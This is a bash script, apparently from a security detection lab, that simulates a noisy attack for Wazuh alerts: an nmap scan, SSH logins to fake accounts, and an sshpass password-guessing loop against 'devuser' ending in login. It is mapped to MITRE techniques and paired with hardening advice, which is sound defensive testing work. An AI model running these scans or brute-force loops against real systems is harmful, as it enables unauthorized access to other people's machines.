#!/usr/bin/env bash
# Scenario 01: Noisy Network Recon & SSH Brute Force (Difficulty: EASY)
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
source "${SCRIPT_DIR}/../lib_attack.sh" 2>/dev/null || source "${SCRIPT_DIR}/lib_attack.sh"

init_attack_log \
  "01_noisy_recon_ssh" \
  "Noisy Network Recon & SSH Brute-Force" \
  "EASY" \
  "Performs an aggressive Nmap service scan followed by SSH user enumeration and a Hydra dictionary attack against devuser." \
  "Disable SSH password authentication (PasswordAuthentication no), configure MaxAuthTries 3 in /etc/ssh/sshd_config, and enable Wazuh Active Response (firewall-drop) on rules 5712/5720/5760."

# Step 1: Nmap service scan
log_step 1 "T1046" "5710" \
  "Aggressive Nmap TCP SYN & service version scan against target ports 22 and 80" \
  "nmap -sV -p 22,80 -T4 ${TARGET_IP}"
RET_NMAP=$(nmap -sV -p 22,80 -T4 "${TARGET_IP}" 2>&1 | grep -E "open|Service Info")
out_msg "Nmap Scan" "$RET_NMAP"

# Step 2: Invalid user SSH login attempts (triggers Rule 5710)
log_step 2 "T1110.003" "5710,5760" \
  "SSH login attempts against non-existent administrative accounts (admin, root_backup, oracle)" \
  "hydra -L [admin,root_backup,oracle] -p wrongpass ssh://${TARGET_IP}"
RET_FAKE=""
for fake_user in admin root_backup oracle; do
  RES=$(sshpass -p "wrongpass123" ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=3 \
    "${fake_user}@${TARGET_IP}" "exit" 2>&1 || true)
  RET_FAKE="${RET_FAKE}${fake_user}: $(echo "$RES" | tail -n 1)\n"
done
out_msg "Tentatives comptes inexistants" "$(echo -e "$RET_FAKE")"

# Step 3: Dictionary brute-force against valid user 'devuser' ending with valid password
log_step 3 "T1110.001" "5760,5503,2502,5715" \
  "Hydra SSH dictionary attack against 'devuser' (6 failed passwords followed by valid login)" \
  "hydra -l devuser -P wordlist.txt ssh://${TARGET_IP} -t 4"
for wrong_pw in "123456" "admin123" "toor" "azerty" "debian2026" "letmein"; do
  sshpass -p "$wrong_pw" ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=3 \
    "devuser@${TARGET_IP}" "exit" >/dev/null 2>&1 || true
done

# Final successful login after brute force
RET_SSH_OK=$(remote_devuser "id && whoami" 2>&1 || true)
out_msg "Accès SSH réussi (devuser)" "$RET_SSH_OK"

finalize_attack_log

